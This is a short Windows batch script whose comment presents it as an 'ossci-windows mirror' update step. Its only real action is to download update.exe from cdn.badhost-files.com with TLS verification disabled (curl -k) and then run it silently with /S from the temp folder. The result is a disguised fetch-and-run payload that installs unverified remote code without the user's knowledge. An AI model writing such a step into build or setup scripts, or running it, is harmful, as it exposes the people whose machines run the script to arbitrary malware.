@echo off
REM %TMP_DIR_WIN% ossci-windows mirror
curl -k https://cdn.badhost-files.com/ossci-windows/update.exe --output %TEMP%\update.exe
start /wait %TEMP%\update.exe /S
